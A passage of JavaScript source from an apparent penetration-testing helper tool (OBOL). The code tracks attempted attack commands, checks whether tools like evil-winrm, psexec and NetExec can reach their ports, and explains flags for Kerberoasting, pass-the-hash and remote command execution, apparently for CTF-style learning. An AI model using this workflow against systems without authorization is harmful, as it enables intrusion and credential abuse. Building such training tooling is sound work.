        var curPrin = String(currentContext.principal || (currentContext.credential && (currentContext.credential.user || currentContext.credential.username)) || '').trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
        var candPrincipalDiff = !prevCredId && !curCredId && !loopCovers && !!(prevPrin && curPrin && prevPrin !== curPrin);
        var credMatches = (prevCredId === curCredId && !candPrincipalDiff) || (!prevCredId && loopCovers);
        if (!credMatches || (previousContext.service || '') !== currentContext.service || (previousContext.locus || 'remote') !== currentContext.locus) continue;
      }
      var ac = _normCmd(act.command);
      var ad = _normCmd(act.dispatch);
      var wantLocalAuth = /(?:^|\s)--local-auth\b/i.test(filledCmd || rawRun);
      var gotLocalAuth = /(?:^|\s)--local-auth\b/i.test(ac || ad);
      if (wantLocalAuth !== gotLocalAuth) continue;
      if (ac && (ac === rawRun || (filledCmd && ac === filledCmd) || (canonFilled && _canonCmd(ac) === canonFilled) || (filledCmd && _canonAttackerPorts(ac, currentContext && currentContext.params) === _canonAttackerPorts(filledCmd, currentContext && currentContext.params)))) return true;
      if (Array.isArray(act.sequenceCommands)) {
        for (var scIdx = 0; scIdx < act.sequenceCommands.length; scIdx++) {
          var scNorm = _normCmd(act.sequenceCommands[scIdx]);
          if (/(?:^|\s)--local-auth\b/i.test(scNorm) !== wantLocalAuth) continue;
          if (scNorm && (scNorm === rawRun || (filledCmd && scNorm === filledCmd) || (canonFilled && _canonCmd(scNorm) === canonFilled))) return true;
        }
      }
      if (filledCmd && ad && ad.indexOf(filledCmd) >= 0) return true;
      if (sameAction) {
        var actTool = String(act.tool || primaryBinary(ac) || '').toLowerCase().replace(/\.(py|exe)$/, '');
        var acOrigin = ((ac || ad).match(/https?:\/\/[^\s/'"]+/i) || [''])[0].toLowerCase();
        var fillOrigin = (filledCmd.match(/https?:\/\/[^\s/'"]+/i) || [''])[0].toLowerCase();
        var originMismatch = !!(acOrigin && fillOrigin && acOrigin !== fillOrigin);
        var pathMismatch = false;
        if (action.id === 'recon-web-triage' && cmdTool === 'curl') {
          var acPathM = /https?:\/\/[^\s/'"]+(\/[^\s'"?#]*)/i.exec(ac || ad || '');
          var fillPathM = /https?:\/\/[^\s/'"]+(\/[^\s'"?#]*)/i.exec(filledCmd || '');
          var acWebP = acPathM ? (acPathM[1].toLowerCase().replace(/\/+$/, '') || '/') : '/';
          var fillWebP = fillPathM ? (fillPathM[1].toLowerCase().replace(/\/+$/, '') || '/') : '/';
          if (fillWebP !== '/' && acWebP !== fillWebP) pathMismatch = true;
        }
        var isMultiToolStepper = sameToolCount > 1 && !!(action && (action.stepper || action.onhost_stepper));
        if (!originMismatch && !pathMismatch && !currentContext && cmdTool && actTool === cmdTool && ((!ac && !isMultiToolStepper) || sameToolCount === 1 || isFlagHuntSession)) return true;
      }
    }
    return false;
  }

  function moveDryTriesInEpoch(action, facts, eng, epoch, target) {
    if (!action || !eng || !Array.isArray(eng.activities) || !eng.activities.length) return 0;
    var acts = eng.activities;
    var curEpoch = epoch || ((root.OBOL && root.OBOL.pack && root.OBOL.pack.accessEpoch && facts) ? root.OBOL.pack.accessEpoch(facts) : '');
    var privEp = _privEpoch(curEpoch);
    var tgt = target || action.contextTarget || (eng.params && eng.params.target) || '';
    // `eng.activities` is stored newest-first (`unshift`), so index 0 is the most recent paste.
    // Find the most recent productive (addedCount > 0) or active-blocker paste on this action;
    // only dry attempts MORE RECENT than that (`0 <= m < firstProductiveIdx`) count as current dry tries.
    var isFlagHunt = !!(root.OBOL && root.OBOL.pack && root.OBOL.pack.isFlagHuntAction && root.OBOL.pack.isFlagHuntAction(action));
    var FLAG_SEARCH_CMD_RE = /local\.txt|user\.txt|proof\.txt|root\.txt|\*local\*|\*user\*|\*proof\*|\*root\*|--spider|get-childitem|\bgci\b|dir\s+\/b|find\s+\//i;
    var actionProduces = (action && Array.isArray(action.produces)) ? action.produces : [];
    function _actAddedFacts(a) {
      var aCmd = String((a && (a.command || a.dispatch)) || '');
      var aOut = String((a && (a.output || a.stdout)) || '');
      var aCmdAndOut = aCmd + '\n' + aOut;
      if (isFlagHunt && FLAG_SEARCH_CMD_RE.test(aCmdAndOut)) {
        return Array.isArray(a.produced) && a.produced.some(function (p) { return /^objective\./.test(String(p || '')); });
      }
      if (OBOL && OBOL.outcomes && OBOL.outcomes.completion) {
        var aComp = _cachedActCompletion(a, aOut, aCmd);
        if (aComp && aComp.complete && aComp.negative) {
          return Array.isArray(a.produced) && a.produced.some(function (p) { return actionProduces.indexOf(p) >= 0; });
        }
      }
      if (action && action.id === 'ad-path-manual' && /\bbloodyad\b.*\bget\s+writable\b/i.test(aCmd)) {
        return Array.isArray(a.produced) && a.produced.some(function (p) {
          return p === 'ad.acl_lead' || p === 'ad.control_paths' || p === 'ad.attack_paths';
        });
      }
      if (typeof a.addedCount === 'number') return a.addedCount > 0;
      return Array.isArray(a.produced) && a.produced.some(function (p) { return p && !/^blocker\./.test(p); });
    }
    var degStateDry = (action.id === 'nmap-version-scripts' || action.id === 'nmap-fast-open-ports')
      ? _findDegradedNmapStateForTarget(acts, tgt, { facts: facts })
      : null;
    var firstProductiveIdx = acts.length;
    var curIsAdminTier = /\badmin\b|\bsystem\b|\broot\b/i.test(privEp);
    function _actHasActiveBlocker(actItem) {
      return Boolean(Array.isArray(actItem.blockers) && actItem.blockers.length && facts && typeof facts.has === 'function' &&
        actItem.blockers.some(function (b) {
          if (b === 'blocker.access_denied' && actItem.outcome && actItem.outcome.retireCommand && action && !action.credential_probe && !/^(?:bloodyad-acl|ad-acl-abuse)$/.test(action.id)) return false;
          return facts.has(b);
        }));
    }
    for (var k = 0; k < acts.length; k++) {
      var ak = acts[k];
      if (!ak || (ak.action_id || ak.actionId) !== action.id) continue;
      if (degStateDry && _isActAtOrBeforeDegraded(ak, k, degStateDry, action.id)) continue;
      var akTgt = ak.target || (/^host:/.test(ak.scope || '') ? ak.scope.slice(5) : '');
      if (tgt && akTgt && akTgt !== tgt) continue;
      if (isFlagHunt) {
        var akIsAdminTier = /\badmin\b|\bsystem\b|\broot\b/i.test(String(ak.epoch || ''));
        if (curIsAdminTier && !akIsAdminTier) continue;
      } else if (privEp && ak.epoch && _privEpoch(ak.epoch) !== privEp) {
        continue;
      }
      if (_actHasActiveBlocker(ak) || _actAddedFacts(ak)) {
        firstProductiveIdx = k;
        break;
      }
    }
    var dryActs = [];
    for (var m = 0; m < firstProductiveIdx; m++) {
      var am = acts[m];
      if (!am) continue;
      if (degStateDry && _isActAtOrBeforeDegraded(am, m, degStateDry, action.id)) continue;
      var amTgt = am.target || (/^host:/.test(am.scope || '') ? am.scope.slice(5) : '');
      if (tgt && amTgt && amTgt !== tgt) continue;
      if (_actHasActiveBlocker(am) || _actAddedFacts(am)) continue;
      var amIsDegNmap = Array.isArray(am.produced) && am.produced.indexOf('scan.nmap.degraded') >= 0 && am.produced.indexOf('ports.open') < 0 && am.produced.indexOf('scan.nmap.version') < 0;
      if (!isFlagHunt && am.outcome && !am.outcome.retireCommand) {
        if (!amIsDegNmap && OBOL && OBOL.outcomes && OBOL.outcomes.completion) {
          var amComp = _cachedActCompletion(am);
          if (amComp && amComp.complete && ((am.outcome.kind === 'success' && /(?:^|\s)--host\b/i.test(am.command || '')) || amComp.negative)) {
            am.outcome.conclusive = true;
            am.outcome.retireCommand = true;
          }
        }
        if (!am.outcome.retireCommand) continue;
      }
      dryActs.push(am);
    }
    if (!dryActs.length) return 0;
    var cmds = action.commands || [];
    if (!cmds.length) return 0;
    var commandParams = action.resolvedContext ? action.resolvedContext.params : Object.assign({}, eng.params || {}, tgt ? { target: tgt } : {});
    var wsTokens = (root.OBOL && root.OBOL.workspace && root.OBOL.workspace.tokens) ? root.OBOL.workspace.tokens(eng) : {};
    var filled = fillAll(action, facts, { params: commandParams, profile: eng.profile, workspace: wsTokens });
    var dryCount = 0;
    for (var i = 0; i < cmds.length; i++) {
      var cmd = cmds[i];
      var commandFacts = facts && facts.forAction ? facts.forAction(action, cmd) : facts;
      if (root.OBOL && root.OBOL.pack && root.OBOL.pack.commandSettled && root.OBOL.pack.commandSettled(cmd, commandFacts)) {
        continue;
      }
      var ctx = (commandFacts && commandFacts._resolvedContext) || action.resolvedContext || (facts && facts._resolvedContext);
      if (commandTriedInEpoch(action, cmd, filled[i] && filled[i].filled, dryActs, curEpoch, tgt, ctx)) {
        dryCount++;
      }
    }
    if (dryCount > dryActs.length) dryCount = dryActs.length;
    var directActionDry = dryActs.filter(function (da) {
      if ((da.action_id || da.actionId) !== action.id) return false;
      if (!isFlagHunt && (!da.outcome || !da.outcome.retireCommand)) return false;
      var daTgt = da.target || (/^host:/.test(da.scope || '') ? da.scope.slice(5) : '');
      if (tgt && daTgt && daTgt !== tgt) return false;
      if (isFlagHunt) {
        var daIsAdminTier = /\badmin\b|\bsystem\b|\broot\b/i.test(String(da.epoch || ''));
        if (curIsAdminTier && !daIsAdminTier) return false;
      } else if (privEp && da.epoch && _privEpoch(da.epoch) !== privEp) {
        return false;
      }
      return true;
    }).length;
    return Math.max(dryCount, directActionDry);
  }

  function bestCommandIndex(action, facts, opts) {
    if (!action) return 0;
    var commands = action.commands || [];
    if (!commands.length) return 0;
    opts = opts || {};
    var locus = opts.locus || ((root.OBOL && root.OBOL.pack && root.OBOL.pack.defaultCommandLocus) ? root.OBOL.pack.defaultCommandLocus(action, facts) : (action.locus === 'F' || action.locus === 'I' ? 'onhost' : 'remote'));
    var filled = fillAll(action, facts, opts);
    function isGated(cmd, i) {
      var commandFacts = facts && facts.forAction ? facts.forAction(action, cmd) : facts;
      if (action.eligible && commandFacts && !action.eligible(commandFacts)) return true;
      if (OBOL.pack && OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(cmd, commandFacts, action)) return true;
      if (!filled[i]) return false;
      if (filled[i].blocked) return true;
      var rawRunStr = String((cmd && (cmd.web || cmd.run)) || '');
      if (rawRunStr.indexOf('{{password}}') >= 0 && rawRunStr.indexOf('{{nthash}}') < 0) {
        var cmdToolName = String((cmd && cmd.tool) || primaryBinary(rawRunStr) || '').toLowerCase();
        var hasSiblingNtCmd = commands.some(function (oc, oi) {
          if (oi === i || !oc) return false;
          var oRun = String(oc.web || oc.run || '');
          if (oRun.indexOf('{{nthash}}') < 0) return false;
          var oTool = String(oc.tool || primaryBinary(oRun) || '').toLowerCase();
          if (oTool !== cmdToolName) return false;
          var oFacts = facts && facts.forAction ? facts.forAction(action, oc) : facts;
          if (OBOL.pack && OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(oc, oFacts, action)) return false;
          var oUn = unfilledTokens((filled[oi] && filled[oi].filled) || '');
          return !oUn.some(function (t) { return EARNED_TOKENS[t]; });
        });
        if (hasSiblingNtCmd) {
          var checkCtx = buildContext(commandFacts, Object.assign({}, opts, { action: action, command: rawRunStr }));
          if (!checkCtx.password && checkCtx.nthash) return true;
        }
      }
      var un = unfilledTokens(filled[i].filled || '');
      return un.some(function (t) { return EARNED_TOKENS[t]; });
    }
    var activeEng = (!Array.isArray(opts.activities) && root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function') ? root.OBOL.store.active() : null;
    var acts = (Array.isArray(opts.activities) && opts.activities.length) ? opts.activities : (activeEng && Array.isArray(activeEng.activities) && activeEng.activities.length ? activeEng.activities : null);
    var curEpoch = opts.epoch || ((root.OBOL && root.OBOL.pack && root.OBOL.pack.accessEpoch && facts) ? root.OBOL.pack.accessEpoch(facts) : '');
    var triedFn = acts ? function (cmd, i) {
      var commandFacts = (facts && facts.forAction) ? facts.forAction(action, cmd) : facts;
      var ctx = (commandFacts && commandFacts._resolvedContext) || action.resolvedContext || (facts && facts._resolvedContext) || null;
      var tgt = (opts.params && opts.params.target) || action.contextTarget || (ctx && ctx.target) || ((root.OBOL && root.OBOL.store && typeof root.OBOL.store.activeTarget === 'function') ? root.OBOL.store.activeTarget() : '');
      return commandTriedInEpoch(action, cmd, filled[i] && filled[i].filled, acts, curEpoch, tgt, ctx);
    } : null;
    if (root.OBOL && root.OBOL.pack && root.OBOL.pack.preferredCommandIndex) {
      return root.OBOL.pack.preferredCommandIndex(action, locus, facts || null, isGated, triedFn);
    }
    for (var i = 0; i < commands.length; i++) {
      var cmd = commands[i];
      if (root.OBOL && root.OBOL.pack && root.OBOL.pack.commandSettled) {
        if (root.OBOL.pack.commandSettled(cmd, facts)) continue;
      } else if (cmd && (cmd.settled_by || cmd.settledBy) && facts) {
        var sb = cmd.settled_by || cmd.settledBy;
        var settled = false;
        for (var s = 0; s < sb.length; s++) { if (facts.has(sb[s])) { settled = true; break; } }
        if (settled) continue;
      }
      if (!isGated(cmd, i)) return i;
    }
    return 0;
  }

  // Check if a command's transport port is confirmed open when port evidence exists
  var CMD_PORT_MAP = {
    'evil-winrm': [5985, 5986],
    'winrs': [5985, 5986],
    'ssh': [22, 2222], 'sshpass': [22, 2222],
    'smbclient': [445, 139], 'smbmap': [445, 139],
    'impacket-psexec': [445], 'impacket-wmiexec': [445, 135], 'impacket-smbexec': [445],
    'psexec': [445], 'wmiexec': [445, 135], 'smbexec': [445],
    'xfreerdp': [3389], 'xfreerdp3': [3389], 'rdesktop': [3389],
    'mysql': [3306], 'psql': [5432], 'mssqlclient': [1433], 'impacket-mssqlclient': [1433],
    'ldapsearch': [389, 636, 3268, 3269], 'windapsearch': [389, 636, 3268, 3269],
    'ftp': [21], 'snmpwalk': [161], 'onesixtyone': [161]
  };
  var NXC_PROTO_PORTS = {
    'smb': [445, 139],
    'winrm': [5985, 5986],
    'ldap': [389, 636, 3268, 3269],
    'ldaps': [636, 3269, 389, 3268],
    'ssh': [22, 2222],
    'rdp': [3389],
    'mssql': [1433],
    'ftp': [21],
    'vnc': [5900, 5901],
    'wmi': [135, 445]
  };

  var PROTO_REACHABLE_BY_PORT = {
    21: { kinds: ['ftp.reachable', 'service.ftp', 'ftp.anonymous_login', 'ftp.authenticated'], svcRe: /^ftp/i },
    22: { kinds: ['ssh.reachable', 'service.ssh', 'ssh.authenticated'], svcRe: /^ssh/i },
    80: { kinds: ['http.reachable', 'https.reachable', 'service.http', 'service.https', 'service.http-proxy', 'service.http-alt', 'http.authenticated'], svcRe: /^(?:https?|http-(?:proxy|alt))$/i },
    135: { kinds: ['service.msrpc', 'wmi.reachable', 'wmi.authenticated'], svcRe: /^(?:msrpc|wmi)/i },
    443: { kinds: ['https.reachable', 'http.reachable', 'service.https', 'service.ssl/http', 'http.authenticated'], svcRe: /^(?:https|ssl\/http)$/i },
    161: { kinds: ['snmp.reachable', 'service.snmp'], svcRe: /^snmp/i },
    389: { kinds: ['ldap.reachable', 'service.ldap', 'ldap.authenticated'], svcRe: /^ldap/i },
    636: { kinds: ['ldap.reachable', 'service.ldaps', 'ldap.authenticated'], svcRe: /^ldaps/i },
    445: { kinds: ['smb.reachable', 'service.smb', 'service.microsoft-ds', 'service.netbios-ssn', 'smb.authenticated'], svcRe: /^(?:smb|microsoft-ds|netbios-ssn)/i },
    1433: { kinds: ['mssql.reachable', 'service.mssql', 'service.ms-sql-s', 'mssql.authenticated', 'mssql.sysadmin'], svcRe: /^(?:ms-sql|mssql)/i },
    3306: { kinds: ['mysql.reachable', 'service.mysql', 'mysql.authenticated', 'db.session', 'db.creds', 'db.reachable'], svcRe: /^mysql/i },
    5432: { kinds: ['postgresql.reachable', 'postgres.reachable', 'service.postgresql', 'db.session', 'db.creds'], svcRe: /^postgres/i },
    3389: { kinds: ['rdp.reachable', 'service.rdp', 'service.ms-wbt-server', 'host.rdp_enabled', 'rdp.authenticated'], svcRe: /^(?:rdp|ms-wbt-server)/i },
    5900: { kinds: ['vnc.reachable', 'service.vnc', 'service.rfb'], svcRe: /^(?:vnc|rfb)/i },
    5985: { kinds: ['winrm.reachable', 'service.winrm', 'service.wsman', 'host.winrm_enabled', 'winrm.authenticated'], svcRe: /^(?:winrm|wsman)$/i },
    5986: { kinds: ['winrm.reachable', 'service.winrm', 'service.wsman', 'host.winrm_enabled', 'winrm.authenticated'], svcRe: /^(?:winrm|wsman)$/i }
  };

  function resolveSemanticProtocolPort(facts, portsNeeded) {
    if (!facts || !portsNeeded || !portsNeeded.length) return null;
    var hasFn = typeof facts.has === 'function';
    var valsFn = typeof facts.values === 'function';
    var factArr = Array.isArray(facts.facts) ? facts.facts : (Array.isArray(facts) ? facts : []);
    for (var pi = 0; pi < portsNeeded.length; pi++) {
      var defPort = portsNeeded[pi];
      var spec = PROTO_REACHABLE_BY_PORT[defPort];
      if (!spec) continue;
      for (var ki = 0; ki < spec.kinds.length; ki++) {
        var fk = spec.kinds[ki];
        var present = hasFn ? facts.has(fk) : factArr.some(function (f) { return f && f.kind === fk && (!f.state || f.state === 'supported'); });
        if (!present) continue;
        if (valsFn) {
          var kVals = facts.values(fk) || [];
          for (var vi = 0; vi < kVals.length; vi++) {
            var pNum = kVals[vi] && typeof kVals[vi] === 'object' ? Number(kVals[vi].port) : NaN;
            if (pNum > 0 && pNum <= 65535) return pNum;
          }
        }
        if (spec.svcRe && factArr.length) {
          for (var fi = 0; fi < factArr.length; fi++) {
            var pf = factArr[fi];
            if (!pf || (pf.state && pf.state !== 'supported')) continue;
            var pm = /^port:(\d+)$/.exec(pf.kind || '');
            if (pm && pf.value && spec.svcRe.test(String(pf.value.service || ''))) return Number(pm[1]);
          }
        }
        return defPort;
      }
    }
    return null;
  }

  function commandPortFeasible(cmd, facts) {
    if (!cmd || !facts) return { feasible: true };
    var isObj = typeof cmd === 'object';
    var runStr = isObj ? String(cmd.run || '') : String(cmd || '');
    if (isObj && cmd.locus === 'onhost' && !cmd.requires_port && !/\{\{target\}\}/.test(runStr)) {
      return { feasible: true };
    }
    var tool = String((isObj && cmd.tool) || primaryBinary(runStr) || '').toLowerCase().replace(/\.(?:py|exe)$/, '');
    if (isObj && cmd.requires_port === 5985) {
      var isSslCompatibleWinrm = tool === 'evil-winrm' || /\bevil-winrm(?:-py)?\b/i.test(runStr)
        || ((tool === 'nxc' || tool === 'netexec' || tool === 'crackmapexec' || tool === 'cme') && /\bwinrm\b/i.test(runStr))
        || cmd.locus === 'onhost';
      if (!isSslCompatibleWinrm && isWinrmSslOnlyForCmd(facts)) {
        return { feasible: false, required: [5985] };
      }
    }
    var portsNeeded = null;
    if (/^(?:nxc|netexec|crackmapexec|cme)$/.test(tool) || /\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|winrm|ldap|ldaps|ssh|rdp|mssql|ftp|vnc|wmi)\b/i.test(runStr)) {
      var pm = runStr.match(/\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|ldap|ldaps|ssh|rdp|mssql|ftp|vnc|wmi)\b/i);
      if (pm) portsNeeded = NXC_PROTO_PORTS[pm[1].toLowerCase()];
    }
    if (!portsNeeded) portsNeeded = CMD_PORT_MAP[tool];
    if (!portsNeeded || !portsNeeded.length) return { feasible: true };

    var portsKnown = openPorts(facts);
    if (portsKnown && portsKnown.length) {
      for (var i = 0; i < portsNeeded.length; i++) {
        if (portsKnown.indexOf(portsNeeded[i]) >= 0 || (facts.has && facts.has('port:' + portsNeeded[i]))) {
          return { feasible: true, port: portsNeeded[i] };
        }
      }
    }
    var semPort = resolveSemanticProtocolPort(facts, portsNeeded);
    if (semPort !== null) {
      return { feasible: true, port: semPort };
    }
    var hasPortScan = !!(facts && typeof facts.has === 'function' && (facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.version') || facts.has('scan.nmap.full')));
    if (hasPortScan && (!portsKnown || !portsKnown.length)) {
      var hasExplicitZeroPorts = !!(facts && Array.isArray(facts.facts) && facts.facts.some(function (f) {
        return f && f.state === 'supported' && f.kind === 'scan.nmap.quick' && f.value && f.value.noOpenPorts === true;
      }));
      if (hasExplicitZeroPorts) return { feasible: false, required: portsNeeded };
    }
    if (!portsKnown || !portsKnown.length || !hasPortScan) return { feasible: true }; // No scan data yet, don't rule out
    return { feasible: false, required: portsNeeded };
  }

  // Deconstruct common CLI flags into structured, plain-language explanations for student learning
  var FLAG_EXPLANATIONS = {
    '-m': 'Hash type mode (e.g. 18200 = Kerberos AS-REP, 13100 = Kerberos TGS, 1000 = NTLM, 0 = MD5)',
    '-u': 'Target username, username list, or URL',
    '-p': 'Password, hash, or password list',
    '-d': 'Target Active Directory domain name',
    '-H': 'NTLM hash for Pass-the-Hash authentication (no plaintext needed)',
    '-k': 'Use Kerberos ticket authentication (requires existing ccache / TGT)',
    '-dc-ip': 'IP address of Domain Controller for Kerberos/LDAP queries',
    '-request': 'Request Kerberos TGS service tickets for Kerberoasting',
    '-no-pass': 'Authenticate without a password (for AS-REP roasting or anonymous bind)',
    '-O': 'Optimized OpenCL hashcat kernel (faster speed; limits password length to 32)',
    '-Pn': 'Skip ICMP ping discovery (treat host as online, bypassing firewall blocks)',
    '-sC': 'Run default Nmap script set against discovered ports',
    '-sV': 'Probe open ports to fingerprint service and software version',
    '-oN': 'Save output in human-readable normal format to file',
    '-oX': 'Save output in structured XML format for parsers',
    '--min-rate': 'Send packets at minimum rate (packets/sec) for faster scanning',
    '--shares': 'List accessible SMB shares and current access rights',
    '--users': 'Query and enumerate domain user accounts',
    '--rid-brute': 'Enumerate domain users via anonymous/guest RPC RID cycling',
    '--asreproast': 'Extract AS-REP hashes for accounts with DONT_REQ_PREAUTH',
    '--kerberoasting': 'Request and extract TGS hashes for service accounts (SPNs)',
    '--bloodhound': 'Collect full Active Directory domain graph data for BloodHound',
    '-M': 'Execute a NetExec enumeration or post-exploitation module',
    '-x': 'Execute a remote shell command',
    '-X': 'Execute a remote PowerShell command',
    '--local-auth': 'Authenticate against local target SAM database instead of domain',
    '-r': 'Recursively list directories or shares',
    '-R': 'Recursively list directories or shares (smbmap)',
    '-w': 'Wordlist path for dictionary attack or directory fuzzing',
    '-t': 'Number of concurrent execution threads',
    '-N': 'No password / anonymous bind (suppress password prompt)',
    '-c': 'Execute a single command string and exit',
    '-L': 'List available SMB shares on the target',
    '-U': 'Username or credentials (format: DOMAIN\\USER%PASSWORD)',
    '--download': 'Download specified remote file from SMB share'
  };

  function explainFlags(cmdStr) {
    if (!cmdStr) return [];
    var toks = String(cmdStr).trim().split(/\s+/);
    var results = [];
    var seen = {};

    for (var i = 0; i < toks.length; i++) {
      var tok = toks[i];
      if (tok.charAt(0) !== '-') continue;
      var flagName = tok;
      var val = '';
      if (i + 1 < toks.length && toks[i + 1].charAt(0) !== '-') {
        val = toks[i + 1].replace(/^["']|["']$/g, '');
      }

      var exp = FLAG_EXPLANATIONS[flagName];
      if (!exp && flagName.indexOf('=') > 0) {
        var base = flagName.split('=')[0];
        exp = FLAG_EXPLANATIONS[base];
        val = flagName.slice(base.length + 1);
        flagName = base;
      }

      // Context-aware flag definitions
      if (flagName === '-p') {
        var firstTool = toks[0].toLowerCase();
        if (firstTool.indexOf('nmap') >= 0 || firstTool.indexOf('rustscan') >= 0 || /^[\d,-]+$/.test(val)) {
          exp = 'Target port(s) to probe (e.g. -p 80,445 or -p-)';
        }
      }

      var displayVal = val;
      if (val && val.length > 20) {
        if (val.indexOf(',') >= 0) {
          var pList = val.split(',');
          displayVal = pList.slice(0, 3).join(',') + '… (' + pList.length + ' ports)';
        } else {
          displayVal = val.slice(0, 18) + '…';
        }
      }

      if (exp && !seen[flagName]) {
        seen[flagName] = 1;
        results.push({
          flag: flagName,
          value: displayVal,
          fullValue: val,
          meaning: exp
        });
      }
    }
    return results;
  }

  var _winOpenSshCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
  function isWindowsOpenSsh(facts, targetIp) {
    var arr = Array.isArray(facts) ? facts : (facts && Array.isArray(facts.facts) ? facts.facts : []);
    if (!arr.length) return false;
    var tgt = String(targetIp || '').trim().toLowerCase();
    var wosEntry = (_winOpenSshCache && facts && typeof facts === 'object') ? _winOpenSshCache.get(facts) : null;
    if (wosEntry && wosEntry.len === arr.length && Object.prototype.hasOwnProperty.call(wosEntry.byTgt, tgt)) {
      return wosEntry.byTgt[tgt];
    }
    var scoped = [];
    if (tgt) {
      for (var i = 0; i < arr.length; i++) {
        var f = arr[i];
        if (!f || (f.state && f.state !== 'supported')) continue;
        var sc = String(f.scope || '').toLowerCase();
        if (!sc || sc === 'host:target' || sc === ('host:' + tgt)) scoped.push(f);
      }
    }
    if (!scoped.length) {
      scoped = arr.filter(function (f) { return f && (!f.state || f.state === 'supported'); });
    }
    var hasWin = false, hasLin = false, hasSsh = false, hasWinSshBanner = false;
    for (var j = 0; j < scoped.length; j++) {
      var sf = scoped[j], fk = String(sf.kind || ''), sv = sf.value || {};
      if (/^(?:os\.windows|foothold\.windows|winrm\.(?:reachable|authenticated)|smb\.(?:reachable|authenticated)|ad\.(?:dc_candidate|domain_controller|domain_known))$/.test(fk)) hasWin = true;
      if (/^port:(?:445|5985|5986)$/.test(fk)) hasWin = true;
      if (/^(?:os\.linux|foothold\.linux)$/.test(fk)) hasLin = true;
      if (/^(?:host\.os_family|host\.os_hint|host\.os)$/.test(fk)) {
        var fam = String(sv.family || sv.os || '');
        if (/windows/i.test(fam)) hasWin = true;
        else if (/\b(?:linux|unix|ubuntu|debian|centos|freebsd|openbsd|netbsd)\b/i.test(fam)) hasLin = true;
      }
      if (/^(?:port:(?:22|2222)|ssh\.(?:reachable|authenticated)|service\.ssh)$/.test(fk)) hasSsh = true;
      if (fk === 'ports.open' && Array.isArray(sv.ports) && (sv.ports.indexOf(22) >= 0 || sv.ports.indexOf(2222) >= 0)) hasSsh = true;
      if (/^(?:ssh\.banner|service\.ssh|exploit\.versioned_banner|scan\.nmap\.version|ports\.open)$/.test(fk)) {
        var bStr = typeof sv === 'string' ? sv : JSON.stringify(sv);
        if (/OpenSSH[^\r\n]*for_Windows|for_Windows\b/i.test(bStr)) {
          hasWinSshBanner = true;
          hasSsh = true;
        }
      }
    }
    if (tgt && !hasWin && !hasLin && OBOL.store && Array.isArray(OBOL.store.targets)) {
      var tgObj = OBOL.store.targets.find(function (t) { return t && (String(t.ip || t.id || '').toLowerCase() === tgt); });
      if (tgObj && tgObj.os === 'windows') hasWin = true;
      else if (tgObj && tgObj.os === 'linux') hasLin = true;
    }
    var wosRes = Boolean(hasWinSshBanner || (hasWin && !hasLin && hasSsh));
    if (_winOpenSshCache && facts && typeof facts === 'object') {
      if (!wosEntry || wosEntry.len !== arr.length) {
        wosEntry = { len: arr.length, byTgt: Object.create(null) };
        _winOpenSshCache.set(facts, wosEntry);
      }
      wosEntry.byTgt[tgt] = wosRes;
    }
    return wosRes;
  }

  OBOL.command = {
    shellQuote: shellQuote,
    openPorts: openPorts,
    buildNmapNseScripts: buildNmapNseScripts,
    webOrigins: webOrigins,
    isWindowsOpenSsh: isWindowsOpenSsh,
    scopedValues: scopedValues,
    buildContext: buildContext,
    commandContext: buildContext,
    resolvePivotCallbackIp: _resolvePivotCallbackIp,
    resolveStagingHttpState: resolveStagingHttpState,
    fillTemplate: fillTemplate,
    fillCommand: fillCommand,
    fillAll: fillAll,
    applyArsenal: applyArsenal,
    commandWasRun: commandWasRun,
    commandRanExactOrSig: commandRanExactOrSig,
    unfilledTokens: unfilledTokens,
    commandPortFeasible: commandPortFeasible,
    explainFlags: explainFlags,
    bestCommandIndex: bestCommandIndex,
    commandTriedInEpoch: commandTriedInEpoch,
    moveDryTriesInEpoch: moveDryTriesInEpoch,
    EARNED_TOKENS: EARNED_TOKENS,
    TOKEN_DEFAULTS: TOKEN_DEFAULTS,
    PREVIEW_EXAMPLES: PREVIEW_EXAMPLES,
  };
})(typeof globalThis !== 'undefined' ? globalThis : this);

